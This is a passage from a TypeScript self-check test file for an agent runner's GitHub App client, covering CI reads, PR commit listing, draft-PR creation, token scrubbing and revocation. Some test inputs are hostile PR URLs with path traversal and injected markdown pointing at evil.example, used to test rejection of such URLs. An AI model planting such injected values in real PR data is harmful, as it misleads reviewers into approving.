    await is("a dispatched run that passed, then the PR's own run of the workflow, which failed: the first go is the PR's own (real: PR #61)", "Fork Checks=failed|false|1", [wf("Fork Checks", "success", 7, 268, { event: "workflow_dispatch" }), wf("Fork Checks", "failure", 7, 270, { event: "pull_request" })]);
    await is("the same, the PR's run re-run to a pass: failed first, passing now", "Fork Checks=failed*|true|1", [wf("Fork Checks", "success", 7, 268, { event: "workflow_dispatch" }), wf("Fork Checks", "cancelled", 7, 269, { event: "pull_request" }), wf("Fork Checks", "success", 7, 270, { event: "pull_request", run_attempt: 3 })], { 1270: attempt1("failure", "completed", 1270) });
    await is("a workflow only ever dispatched on the commit has its dispatched run as its first go", "Manual=failed|false|1", [wf("Manual", "failure", 9, 3, { event: "workflow_dispatch" })]);
    // An older run that never ran is passed over for the run after it, as a cancelled one is; one still going is not.
    await is("an older run left queued, or awaiting an approval never given, with a newer run after it: the first go is the newer one (real: a Release run queued for a week)", "Release=passed,Docs=failed|false|2", [wf("Release", null, 8, 4, { status: "queued" }), wf("Release", "success", 8, 5), wf("Docs", "action_required", 9, 1), wf("Docs", "failure", 9, 2)]);
    await is("alone on the commit, such a run is the first go, and hasn't finished", "Release=unfinished|false|1", [wf("Release", null, 8, 4, { status: "queued" })]);
    await is("an older run still going is the first go, whatever a newer run of its workflow came to: unfinished, not the newer one's pass", "Brain Checks=unfinished|false|1", [wf("Brain Checks", null, 7, 41, { status: "in_progress" }), wf("Brain Checks", "success", 7, 42)]);
    await is("an older run GitHub marked stale is passed over, as one cancelled is", "Brain Checks=passed|true|1", [wf("Brain Checks", "stale", 7, 41), wf("Brain Checks", "success", 7, 42)]);
    await refused("a first attempt that gives the run's id as a string isn't it", "isn't it", [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })], { 1041: { id: "1041", status: "completed", conclusion: "failure", run_attempt: 1 } });
    // What GitHub says is scrubbed of the read token before it is cut: a cut token no longer matches itself. A spent
    // rate limit is said in the runner's own words: GitHub's name the address asked from.
    {
      const token = `ghp_${"A1b2C3d4E5".repeat(4).slice(0, 36)}`;
      const named = stubFetch(() => json({ total_count: 1, workflow_runs: [wf(`${"w".repeat(41)}${token}`, "failure", 7, 41)] }));
      const got = await prReads({ fetch: named.fetch, app: APP, token }).ciFirst(sha);
      ok(got.ok && got.first[0].name === `${"w".repeat(41)}…` && !JSON.stringify(got).includes("ghp_"), "a workflow's name that ends in the read token, the cut falling inside it: no part of the token is in the name");
      const limited = (withToken: string | null) => prReads({ fetch: stubFetch(() => new Response(JSON.stringify({ message: "API rate limit exceeded for 203.0.113.77. (But here's the good news: Authenticated requests get a higher rate limit.)" }), { status: 403, headers: { "content-type": "application/json", "x-ratelimit-remaining": "0" } })).fetch, app: APP, token: withToken }).ciFirst(sha);
      const bare = await limited(null);
      const held = await limited(token);
      ok(!bare.ok && bare.detail === `GitHub's rate limit is spent (CI's runs on ${sha.slice(0, 12)}): a read token in the runner's github.token raises it from 60 requests an hour` && !held.ok && held.detail === `GitHub's rate limit is spent (CI's runs on ${sha.slice(0, 12)})`, "a spent rate limit is said in the runner's words, never GitHub's, which name the address asked from; the token is suggested only where none is held");
      const refusedPlain = await prReads({ fetch: stubFetch(() => json({ message: "Resource not accessible" }, 403)).fetch, app: APP, token: null }).ciFirst(sha);
      ok(!refusedPlain.ok && refusedPlain.detail === `GitHub answered 403 (CI's runs on ${sha.slice(0, 12)}): Resource not accessible`, "another 403 is still said with GitHub's message");
      const pat = `github_pat_${"11MADEUP0aZ_Zy9Xw8Vu7Ts6Rq5P".repeat(3)}`;
      const odd = await prReads({ fetch: stubFetch(() => json({ number: 7, state: pat, merged: pat, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/7", head: { ref: "agent/smd-9-fix-the-thing", sha, repo: { full_name: "MHarris-SgyMd/OB1" } }, base: { ref: "main", repo: { full_name: "MHarris-SgyMd/OB1" } }, user: { login: APP.botLogin } })).fetch, app: APP, token: pat }).pr(7, "agent/smd-9-fix-the-thing");
      ok(!odd.ok && odd.detail.includes("in a state the runner doesn't read") && !odd.detail.includes("github_pat_") && !odd.detail.includes("MADEUP"), `a PR whose state and merged word are the read token: neither is shown, whole or cut (${odd.ok ? "read" : odd.detail})`);
    }
    // More runs on a commit than one page: every page is read, to GitHub's count.
    {
      const many = Array.from({ length: 150 }, (_, i) => wf(`W${i}`, i === 149 ? "failure" : "success", 100 + i, 1));
      const paged = stubFetch((m, u) => {
        const page = /[?&]page=(\d+)$/.exec(u);
        return page && u.includes(`head_sha=${sha}`) ? json({ total_count: many.length, workflow_runs: many.slice((Number(page[1]) - 1) * 100, Number(page[1]) * 100) }) : json({ message: "unrouted" }, 404);
      });
      const got = await prReads({ fetch: paged.fetch, app: APP, token: null }).ciFirst(sha);
      ok(got.ok && got.runs === 150 && got.first.filter((f) => f.result === "failed").map((f) => f.name).join() === "W149" && !got.passingNow && paged.sent.length === 2, "150 runs on a commit are read over two pages: the failed one on the second is seen");
      const endless = stubFetch(() => json({ total_count: 10_000, workflow_runs: many.slice(0, 100) }));
      const over = await prReads({ fetch: endless.fetch, app: APP, token: null }).ciFirst(sha);
      ok(!over.ok && over.detail.includes("more CI runs than the runner reads (500)") && endless.sent.length === 5, "more than five pages of runs is a refusal, never a judgement on the first 500");
    }
    await refused("a re-run listed with no id can't have its first attempt asked for", "with no id", [{ ...wf("Brain Checks", "success", 7, 41, { run_attempt: 2 }), id: undefined }]);
    const notSha = await prReads({ fetch: stubFetch(() => json({})).fetch, app: APP, token: null }).ciFirst("main");
    ok(!notSha.ok && notSha.detail.includes("full commit id"), "`ciFirst` refuses a commit that isn't a full id unread, as `ci` does");
    // Step 0's own read asks for no attempt, whatever the runs' attempts: only a report's read does.
    const stepZero = stubFetch((m, u) => (u.includes("/attempts/") ? json({ message: "x" }, 500) : json({ total_count: 1, workflow_runs: [wf("Brain Checks", "success", 7, 41, { run_attempt: 2 })] })));
    const standing = await prReads({ fetch: stepZero.fetch, app: APP, token: null }).ci(sha);
    ok(standing.ok && standing.finished && standing.failed.length === 0 && stepZero.sent.length === 1 && JSON.stringify(Object.keys(standing).sort()) === JSON.stringify(["failed", "finished", "ok", "runs"]), "step 0's read of CI is as it was: one request, the newest run of each workflow, and nothing of a first go in its answer");
  });

  await section("prReads: a PR's commits, oldest first, each with how many parents it has (SMD-4091)", async () => {
    const id = (i: number): string => i.toString(16).padStart(40, "0");
    const row = (i: number, parents = 1) => ({ sha: id(i), parents: Array.from({ length: parents }, () => ({ sha: id(0) })), commit: { message: "ignored" } });
    const paged = (pages: unknown[][]) => {
      const f = stubFetch((m, u) => {
        const page = /^https:\/\/api\.github\.com\/repos\/MHarris-SgyMd\/OB1\/pulls\/901\/commits\?per_page=100&page=(\d+)$/.exec(u);
        return page ? json(pages[Number(page[1]) - 1] ?? []) : json({ message: "unrouted" }, 404);
      });
      return { r: prReads({ fetch: f.fetch, app: APP, token: null }), f };
    };
    const few = paged([[row(1), row(2, 2), row(3, 0)]]);
    const got = await few.r.commits(901);
    ok(got.ok && got.commits.map((c) => `${c.sha === id(got.commits.indexOf(c) + 1)}:${c.parents}`).join() === "true:1,true:2,true:0" && !got.more && few.f.sent.length === 1, "a short page is the whole list: each commit's id and its parents counted, in GitHub's order");
    const hundreds = Array.from({ length: 100 }, (_, i) => row(i + 1));
    const two = paged([hundreds, [row(101)]]);
    const twoGot = await two.r.commits(901);
    ok(twoGot.ok && twoGot.commits.length === 101 && !twoGot.more && two.f.sent.length === 2, "a full page is followed by the next");
    const exact = paged([hundreds, []]);
    const exactGot = await exact.r.commits(901);
    ok(exactGot.ok && exactGot.commits.length === 100 && !exactGot.more, "a full page that was the last: the empty one after it ends the list");
    const capped = paged([hundreds, hundreds, hundreds.slice(0, 50), [row(999)]]);
    const cappedGot = await capped.r.commits(901);
    ok(cappedGot.ok && cappedGot.commits.length === 250 && cappedGot.more && capped.f.sent.length === 3, "as many as GitHub lists for a PR (250): said to have more");
    const endless = paged([hundreds, hundreds, hundreds, hundreds, hundreds]);
    const endlessGot = await endless.r.commits(901);
    ok(endlessGot.ok && endlessGot.commits.length === 300 && endlessGot.more && endless.f.sent.length === 3, "a GitHub that went on listing full pages is read three pages and no further");
    for (const [what, bad] of [["no id", { parents: [] }], ["an id that isn't a commit's", { sha: "main", parents: [] }], ["no parents", { sha: id(1) }]] as const) {
      const r = await paged([[row(1), bad]]).r.commits(901);
      ok(!r.ok && r.detail.includes("no id or no parents"), `a commit with ${what} is refused, the list not read short`);
    }
    const notList = await prReads({ fetch: stubFetch(() => json({ message: "x" })).fetch, app: APP, token: null }).commits(901);
    ok(!notList.ok && notList.detail.includes("isn't a list"), "an answer that isn't a list isn't read as none");
    const down = await prReads({ fetch: stubFetch(() => json({ message: "Server Error" }, 502)).fetch, app: APP, token: null }).commits(901);
    ok(!down.ok && down.detail.includes("502") && down.detail.includes("PR #901's commits"), "a refusal comes back as words that name the read, never thrown");
    const underGot = await paged([hundreds, hundreds, hundreds.slice(0, 49)]).r.commits(901);
    ok(underGot.ok && underGot.commits.length === 249 && !underGot.more, "one fewer than GitHub lists (249): the list is whole");
  });

  /** A PR client over a routed stand-in, minting from the token route. */
  const prClient = (route: (m: string, u: string, b: unknown) => Response | null) => {
    const f = stubFetch((m, u, b) => tokenRoute(m, u) ?? route(m, u, b) ?? json({ message: "unrouted" }, 404));
    const c = appClient({ app: APP, pem: PEM, fetch: f.fetch, git: async () => ({ code: 1, stdout: "", stderr: "" }), bareRepo: "/nowhere", home: "/nowhere", now: () => NOW });
    return { c, sent: f.sent };
  };
  const LIST = `https://api.github.com/repos/MHarris-SgyMd/OB1/pulls?state=open&per_page=10&head=${encodeURIComponent(`MHarris-SgyMd:${BRANCH}`)}`;
  const PULLS = "https://api.github.com/repos/MHarris-SgyMd/OB1/pulls";
  const OPEN = { title: "[core] Fix the thing (SMD-1234)", head: BRANCH, base: "main", body: "the body" };

  await section("openDraftPr: none open — a draft PR from the branch, to main, with the body", async () => {
    let posted: Record<string, unknown> | null = null;
    const { c, sent } = prClient((m, u, b) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? ((posted = b as Record<string, unknown>), json(prRow(), 201)) : null));
    const r = await c.openDraftPr(OPEN);
    ok(r.ok && r.number === 901 && r.url === "https://github.com/MHarris-SgyMd/OB1/pull/901", "the PR's number and URL");
    ok(JSON.stringify(posted) === JSON.stringify({ title: OPEN.title, head: BRANCH, base: "main", body: "the body", draft: true }), "posted as a draft, head the branch of this repo, base main");
    ok(sent.filter((s) => s.url.startsWith("https://api.github.com/repos/")).every((s) => (s.init.headers as Record<string, string>).Authorization === `Bearer ${TOKEN}`), "the installation token, not the JWT, goes to the repo's API");
    ok(mints(sent) === 1 && revoked(sent).join() === TOKEN && sent.at(-1)?.init.method === "DELETE", "one token, revoked last");
  });

  await section("openDraftPr: the App's PR already open from the branch is the answer — no second PR", async () => {
    const { c, sent } = prClient((m, u) => (m === "GET" && u === LIST ? json([prRow({ number: 900, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/900" })]) : null));
    const r = await c.openDraftPr(OPEN);
    ok(r.ok && r.number === 900 && !sent.some((s) => s.init.method === "POST" && s.url === PULLS), "PR 900 is answered, nothing posted");
  });

  await section("openDraftPr: an open PR from the branch that isn't the App's, or isn't this repo's, isn't taken for it", async () => {
    for (const [what, row] of [
      ["someone else's", prRow({ user: { login: "MHarris-SgyMd" } })],
      ["from another repo's branch", prRow({ head: { ref: BRANCH, repo: { full_name: "someone/OB1" } } })],
      ["of another branch", prRow({ head: { ref: "agent/smd-1-other", repo: { full_name: "MHarris-SgyMd/OB1" } } })],
      ["with a URL elsewhere", prRow({ html_url: "https://evil.example/pull/900" })],
      ["with a URL past its number", prRow({ html_url: "https://github.com/MHarris-SgyMd/OB1/pull/900/files" })],
      ["with a path out of the repo", prRow({ html_url: "https://github.com/MHarris-SgyMd/OB1/pull/../../evil/pull/900" })],
      ["with markdown in its URL", prRow({ html_url: "https://github.com/MHarris-SgyMd/OB1/pull/1) **approve** [x](https://evil.example/a) (https://github.com/MHarris-SgyMd/OB1/pull/900" })],
      ["whose number isn't its URL's", prRow({ number: 7 })],
      ["with a number past ten digits", prRow({ number: 2 ** 60, html_url: `https://github.com/MHarris-SgyMd/OB1/pull/${2 ** 60}` })],
      ["with its own number, then more path", prRow({ number: 900, html_url: "https://github.com/MHarris-SgyMd/OB1/pull/900/files" })],
    ] as const) {
      let postedN = 0;
      const { c } = prClient((m, u) => (m === "GET" && u === LIST ? json([row]) : m === "POST" && u === PULLS ? (postedN++, json(prRow(), 201)) : null));
      const r = await c.openDraftPr(OPEN);
      ok(r.ok && r.number === 901 && postedN === 1, `${what}: passed over, and the App's own PR opened`);
    }
  });

  await section("openDraftPr: a 422 whose PR turns up is the PR; no commits, a bad base or someone else's PR is final; any other 422 is retried", async () => {
    let lists = 0;
    const lost = prClient((m, u) => (m === "GET" && u === LIST ? (lists++ === 0 ? json([]) : json([prRow()])) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ message: "A pull request already exists" }] }, 422) : null));
    const r1 = await lost.c.openDraftPr(OPEN);
    ok(r1.ok && r1.number === 901, "a lost answer: the PR is found after the 422");
    const none = prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ resource: "PullRequest", code: "custom", message: "No commits between main and agent/smd-1234-fix-the-thing" }] }, 422) : null));
    const r2 = await none.c.openDraftPr(OPEN);
    ok(!r2.ok && r2.final === true && r2.detail.includes("422") && r2.detail.includes("Validation Failed; No commits between"), "no commits between: final, in GitHub's words from errors[]");
    const badHead = await prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ resource: "PullRequest", field: "head", code: "invalid" }] }, 422) : null)).c.openDraftPr(OPEN);
    ok(!badHead.ok && !badHead.final, "a head GitHub doesn't take yet (just after the push): retried");
    const badBase = await prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ resource: "PullRequest", field: "base", code: "invalid" }] }, 422) : null)).c.openDraftPr(OPEN);
    ok(!badBase.ok && badBase.final === true, "a base GitHub won't take: final");
    const theirs = await prClient((m, u) => (m === "GET" && u === LIST ? json([prRow({ user: { login: "MHarris-SgyMd" } })]) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ resource: "PullRequest", code: "custom", message: "A pull request already exists for MHarris-SgyMd:agent/smd-1234-fix-the-thing." }] }, 422) : null)).c.openDraftPr(OPEN);
    ok(!theirs.ok && theirs.final === true && theirs.detail.includes("not the App's"), "a PR from the branch that someone else opened: final, saying so, not retried forever");
    const spam = await prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ message: "was submitted too quickly" }] }, 422) : null)).c.openDraftPr(OPEN);
    ok(!spam.ok && !spam.final && spam.detail.includes("too quickly"), "any other 422 (an abuse limit) is retried");
    let calls = 0;
    const flaky = await prClient((m, u) => (m === "GET" && u === LIST ? (calls++ === 0 ? json([]) : json({ message: "Server Error" }, 502)) : m === "POST" && u === PULLS ? json({ message: "Validation Failed", errors: [{ message: "A pull request already exists for MHarris-SgyMd:agent/smd-1234-fix-the-thing." }] }, 422) : null)).c.openDraftPr(OPEN);
    ok(!flaky.ok && !flaky.final && flaky.detail.includes("already exists") && flaky.detail.includes("502"), "a 422 whose follow-up lookup fails is retried, not final");
  });

  await section("openDraftPr: other failures are retried, scrubbed, never thrown", async () => {
    const r500 = await prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json({ message: `boom near ${TOKEN}` }, 500) : null)).c.openDraftPr(OPEN);
    ok(!r500.ok && !r500.final && r500.detail.includes("500") && !r500.detail.includes(TOKEN), "a 500: a retry, the token scrubbed from GitHub's words");
    const listFails = await prClient((m, u) => (m === "GET" && u === LIST ? json({ message: "Resource not accessible by integration" }, 403) : null)).c.openDraftPr(OPEN);
    ok(!listFails.ok && !listFails.final && listFails.detail.includes("403") && listFails.detail.includes("not accessible"), "a refused lookup: a retry, nothing posted");
    const f = stubFetch((m, u) => tokenRoute(m, u) ?? Promise.reject(new Error(`socket hang up ${TOKEN}`)));
    const thrown = await appClient({ app: APP, pem: PEM, fetch: f.fetch, git: realGitSpawn, bareRepo: "/x", home: "/x", now: () => NOW }).openDraftPr(OPEN);
    ok(!thrown.ok && !thrown.final && thrown.detail.includes("socket hang up") && !thrown.detail.includes(TOKEN.slice(4, 24)), "a transport failure: a result, no piece of the token left");
    const weird = await prClient((m, u) => (m === "GET" && u === LIST ? json([]) : m === "POST" && u === PULLS ? json(prRow({ user: { login: "someone" } }), 201) : null)).c.openDraftPr(OPEN);
    ok(!weird.ok && !weird.final && weird.detail.includes("isn't the App's"), "a 201 answering someone else's PR is not taken, and retried");
    const notList = await prClient((m, u) => (m === "GET" && u === LIST ? json({ message: "odd" }) : null)).c.openDraftPr(OPEN);
    ok(!notList.ok && !notList.final && notList.detail.includes("isn't a list"), "a PR lookup that answers something not a list is a retry");
  });

  await section("openDraftPr: the repo's case in the config doesn't turn the App's own PR into a stranger's", async () => {
    const f = stubFetch((m, u) => tokenRoute(m, u) ?? (m === "GET" && u.includes("/pulls?state=open") ? json([]) : m === "POST" && u.endsWith("/pulls") ? json(prRow(), 201) : null) ?? json({}, 404));
    const c = appClient({ app: { ...APP, repo: "mharris-sgymd/ob1" }, pem: PEM, fetch: f.fetch, git: realGitSpawn, bareRepo: "/x", home: "/x", now: () => NOW });
    const r = await c.openDraftPr(OPEN);
    ok(r.ok && r.number === 901, "a 201 answering https://github.com/MHarris-SgyMd/OB1/pull/901 is the PR, for a config saying mharris-sgymd/ob1");
  });

  await section("installationRepos: what the installation reaches, read with a token for the whole of it, then revoked", async () => {
    let asked: unknown = null;
    const page = (n: number, from: number) => Array.from({ length: n }, (_, i) => ({ full_name: `o/r${from + i}` }));
    const f = stubFetch((m, u, b) =>
      m === "POST" && u.endsWith("/access_tokens") ? ((asked = b), json({ token: TOKEN, permissions: { metadata: "read" } }, 201))
      : m === "GET" && u.endsWith("/installation/repositories?per_page=100&page=1") ? json({ total_count: 101, repositories: page(100, 0) })
      : m === "GET" && u.endsWith("/installation/repositories?per_page=100&page=2") ? json({ total_count: 101, repositories: [{ full_name: "MHarris-SgyMd/OB1" }] })
      : m === "DELETE" ? new Response(null, { status: 204 }) : json({}, 404));
    const r = await installationRepos(f.fetch, APP, PEM, NOW);
    ok(r.ok && r.repos.length === 101 && r.repos.at(-1) === "MHarris-SgyMd/OB1", "every page is read: 101 repositories");
    ok(JSON.stringify(asked) === JSON.stringify({ permissions: { metadata: "read" } }), "the token is asked for metadata alone, and for no repository in particular (a narrowed one lists only its own)");
    ok(revoked(f.sent).join() === TOKEN, "the token is revoked after");
    const refused = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : m === "POST" ? json({ token: TOKEN }, 201) : json({ message: `no ${TOKEN}` }, 403)));
    const r2 = await installationRepos(refused.fetch, APP, PEM, NOW);
    ok(!r2.ok && r2.detail.includes("403") && !r2.detail.includes(TOKEN.slice(4, 24)) && revoked(refused.sent).join() === TOKEN, "a refused list is said, scrubbed, and the token still revoked");
    const oddShape = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : json({ token: `${TOKEN}\n` }, 201)));
    const r3 = await installationRepos(oddShape.fetch, APP, PEM, NOW);
    ok(!r3.ok && revoked(oddShape.sent).join() === TOKEN, "a metadata token of an odd shape is refused and revoked");
    const huge = stubFetch((m, u) => (m === "DELETE" ? new Response(null, { status: 204 }) : m === "POST" ? json({ token: TOKEN }, 201) : json({ repositories: page(100, Number(/page=(\d+)/.exec(u)?.[1] ?? 0) * 100) })));
    const r4 = await installationRepos(huge.fetch, APP, PEM, NOW);
    ok(!r4.ok && r4.detail.includes("over 1,000") && huge.sent.filter((x) => x.url.includes("/installation/repositories")).length === 10, "past ten full pages the list stops, refused, its token revoked");
    const throws = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 204 }) : m === "POST" ? json({ token: TOKEN }, 201) : Promise.reject(new Error(`reset near ${TOKEN}`))));
    const r5 = await installationRepos(throws.fetch, APP, PEM, NOW);
    ok(!r5.ok && r5.detail.includes("reset near") && !r5.detail.includes(TOKEN.slice(4, 24)) && revoked(throws.sent).join() === TOKEN, "a list request that throws: a result, scrubbed, the token revoked");
    const unrevoked = stubFetch((m) => (m === "DELETE" ? new Response(null, { status: 500 }) : m === "POST" ? json({ token: TOKEN }, 201) : json({ repositories: [{ full_name: "MHarris-SgyMd/OB1" }] })));
    const r6 = await installationRepos(unrevoked.fetch, APP, PEM, NOW);
    ok(r6.ok && r6.revoked === false, "a revoke that doesn't land is told to the caller");
  });

  await section("openDraftPr: a head outside the runner's prefix is refused, nothing sent", async () => {
    const { c, sent } = prClient(() => null);
    const r = await c.openDraftPr({ ...OPEN, head: "MHarris-SgyMd:main" });
    ok(!r.ok && r.final === true && sent.length === 0, "refused as final, no request");
  });

  await section("checkGithubApp end to end: a stand-in GitHub, a fake gh on PATH, and every failure said with its reason", async () => {
    const dir = mkdtempSync(join(tmpdir(), "ghapp-check-"));
    const savedPath = process.env.PATH;
    try {
      const rulesets = join(import.meta.dir, "../../.github/rulesets");
      const ghScript = (works: boolean) => `#!/bin/sh\n${works ? `case "$*" in\n  *rulesets\\?*) printf '1\\n2\\n3\\n' ;;\n  *rulesets/1*) cat '${rulesets}/main.json' ;;\n  *rulesets/2*) cat '${rulesets}/main-merge.json' ;;\n  *rulesets/3*) cat '${rulesets}/tags.json' ;;\nesac\n` : "echo 'HTTP 401: Bad credentials' >&2\nexit 1\n"}`;
      /** A directory holding a fake `gh` that runs `script`. */
      const bin = (name: string, script: string): string => {
        const d = join(dir, name);
        mkdirSync(d);
        writeFileSync(join(d, "gh"), script);
        chmodSync(join(d, "gh"), 0o755);
        return d;
      };
      const goodBin = bin("good", ghScript(true));
      const halfBin = bin("half", `#!/bin/sh\ncase "$*" in\n  *rulesets\\?*) printf 'junk\\n1\\n\\n2\\n3\\n' ;;\n  *rulesets/1*) echo 'HTTP 500' >&2; exit 1 ;;\n  *rulesets/2*) cat '${rulesets}/main-merge.json' ;;\n  *rulesets/3*) cat '${rulesets}/tags.json' ;;\nesac\n`);
      const badBin = bin("bad", ghScript(false));
      const emptyBin = join(dir, "none");
      mkdirSync(emptyBin);
      const cfg = { team: "SMD", initiative: "I", maintainerLinearId: "x", repo: "MHarris-SgyMd/OB1", mainCheckout: "/x", restUrl: null, maintainerGithubLogin: null, githubAppId: "123456", githubAppInstallationId: "7890", githubAppSlug: "ob1-agent-runner", githubAppBotUserId: "4242", limits: { ...DEFAULT_LIMITS }, hours: HOURS };
      const META = TOKEN.replace("123456", "777777");
      const bearer = (init?: RequestInit) => String((init?.headers as Record<string, string> | undefined)?.Authorization ?? "").replace(/^Bearer /, "");
      const github = (over: { app?: Response; installation?: Response; mint?: Response; repos?: Response; bot?: Response; revokeMeta?: number; revokePublish?: number } = {}) => {
        const f = stubFetch((m, u, b) =>
          m === "GET" && u === "https://api.github.com/users/ob1-agent-runner%5Bbot%5D" ? (over.bot ?? json({ login: "ob1-agent-runner[bot]", type: "Bot", id: 4242 }))
          : m === "GET" && u.endsWith("/app") ? (over.app ?? json({ slug: "ob1-agent-runner", permissions: { contents: "write", pull_requests: "write", metadata: "read" } }))
          : m === "GET" && u.endsWith("/app/installations/7890") ? (over.installation ?? json({ repository_selection: "selected" }))
          : m === "POST" && u.endsWith("/access_tokens") ? ((b as { repositories?: unknown })?.repositories ? (over.mint ?? tokenAnswer()) : json({ token: META, permissions: { metadata: "read" } }, 201))
          : m === "GET" && u.includes("/installation/repositories") ? (over.repos ?? json({ total_count: 1, repositories: [{ full_name: "MHarris-SgyMd/OB1" }] }))
          : json({}, 404));
        // DELETE answers by the token it revokes, so each revoke can fail on its own.
        const fetch: Fetch = async (u, init = {}) =>
          (init.method ?? "GET") === "DELETE" ? (f.sent.push({ url: u, init }), new Response(null, { status: bearer(init) === META ? (over.revokeMeta ?? 204) : (over.revokePublish ?? 204) })) : f.fetch(u, init);
        return { fetch, sent: f.sent };
      };
      process.env.PATH = `${goodBin}:/usr/bin:/bin`;
      const good = await checkGithubApp(cfg, PEM, github().fetch);
      ok(good.ok && good.lines.every((l) => l.startsWith("✓")) && good.lines.length === 8, "the App and its bot user as decision 13's and the repo's three rulesets as recorded: eight ✓ and ok");
      const g0 = github();
      await checkGithubApp(cfg, PEM, g0.fetch);
      const botRead = g0.sent.filter((x) => x.url.includes("/users/"));
      ok(botRead.length === 1 && bearer(botRead[0].init) === "", "the bot user is read once, with no token");
      const otherBot = await checkGithubApp(cfg, PEM, github({ bot: json({ login: "ob1-agent-runner[bot]", type: "Bot", id: 99 }) }).fetch);
      ok(!otherBot.ok && otherBot.lines.some((l) => l.startsWith("✗") && l.includes("githubAppBotUserId 4242")), "a bot user id other than the config's fails the check");
      const oldCfg = await checkGithubApp({ ...cfg, githubAppBotUserId: null }, PEM, github().fetch);
      ok(!oldCfg.ok && oldCfg.lines.length === 8 && oldCfg.lines.filter((l) => l.startsWith("✗")).length === 1 && oldCfg.lines.some((l) => l.startsWith("✗") && l.includes("gives no githubAppBotUserId") && l.includes("(4242)")), "a config from before githubAppBotUserId is checked whole: one ✗, naming the id to add");
      const noBot = await checkGithubApp(cfg, PEM, github({ bot: json({ message: "Not Found" }, 404) }).fetch);
      ok(!noBot.ok && noBot.lines.some((l) => l.startsWith("✗") && l.includes("bot user couldn't be read") && l.includes("404")), "a bot user GitHub doesn't know is said with its 404");
      const down = await checkGithubApp(cfg, PEM, github({ app: json({ message: "boom" }, 500) }).fetch);
      ok(!down.ok && down.lines.some((l) => l.startsWith("✗") && l.includes("GitHub answered 500")), "a 500 on GET /app is said as GitHub's 500, not as a wrong key");
      const g1 = github();
      await checkGithubApp(cfg, PEM, g1.fetch);
      ok(g1.sent.filter((x) => (x.init.method ?? "GET") === "GET").every((x) => x.init.redirect === "manual"), "its GETs follow no redirect (SAFE_REQUEST)");
      for (const [which, over] of [["the metadata token's", { revokeMeta: 500 }], ["the publish token's", { revokePublish: 500 }]] as const) {
        const r = await checkGithubApp(cfg, PEM, github(over).fetch);
        ok(!r.ok && r.lines.some((l) => l.includes("couldn't be revoked")), `${which} revoke not landing fails the check, saying so`);
      }
      const noMint = await checkGithubApp(cfg, PEM, github({ mint: json({ message: "Resource not accessible by integration" }, 403) }).fetch);
      ok(!noMint.ok && noMint.lines.some((l) => l.startsWith("✗") && l.includes("couldn't be minted") && l.includes("403")), "the publish's token refused alone fails the check, saying why");
      const noInst = await checkGithubApp(cfg, PEM, github({ installation: json({ message: "Not Found" }, 404) }).fetch);
      ok(!noInst.ok && noInst.lines.some((l) => l.includes("installation couldn't be read") && l.includes("GitHub answered 404")), "a missing installation is said with GitHub's 404");
      const noRepos = await checkGithubApp(cfg, PEM, github({ repos: json({ message: "Bad credentials" }, 401) }).fetch);
      ok(!noRepos.ok && noRepos.lines.some((l) => l.includes("repositories couldn't be read") && l.includes("401")), "a refused repository list is said with its reason");
      const noSign = await checkGithubApp(cfg, "-----BEGIN RSA PRIVATE KEY-----\nAAAA\n-----END RSA PRIVATE KEY-----", github().fetch);
      ok(!noSign.ok && noSign.lines.some((l) => l.includes("couldn't sign a JWT")), "a key that can't sign is said as such");
      process.env.PATH = `${halfBin}:/usr/bin:/bin`;
      const half = await checkGithubApp(cfg, PEM, github().fetch);
      ok(!half.ok && half.lines.some((l) => l.includes("ruleset 1") && l.includes("HTTP 500")), "one ruleset that can't be read fails the check, though the two fences read fine: a partial list isn't judged");
      process.env.PATH = `${badBin}:/usr/bin:/bin`;
      const loggedOut = await checkGithubApp(cfg, PEM, github().fetch);
      ok(!loggedOut.ok && loggedOut.lines.filter((l) => l.includes("rulesets")).length === 1 && loggedOut.lines.some((l) => l.includes("Bad credentials")), "gh refused: one line, with gh's words");
      process.env.PATH = `${emptyBin}`;
      const noGh = await checkGithubApp(cfg, PEM, github().fetch);
      ok(!noGh.ok && noGh.lines.some((l) => l.includes("gh isn't installed")), "no gh: said so");
    } finally {
      process.env.PATH = savedPath;
      rmSync(dir, { recursive: true, force: true });
    }
  });

  console.log(`${passed} passed, ${failed} failed`);
  console.log(failed ? `${failed} failed` : "all passed");
  return failed ? 1 : 0;
}

if (import.meta.main) {
  if (!process.argv.slice(2).includes("--self-check")) {
    console.error("usage: bun scripts/agent-runner/github-check.ts --self-check");
    process.exit(2);
  }
  process.exit(await selfCheck());
}
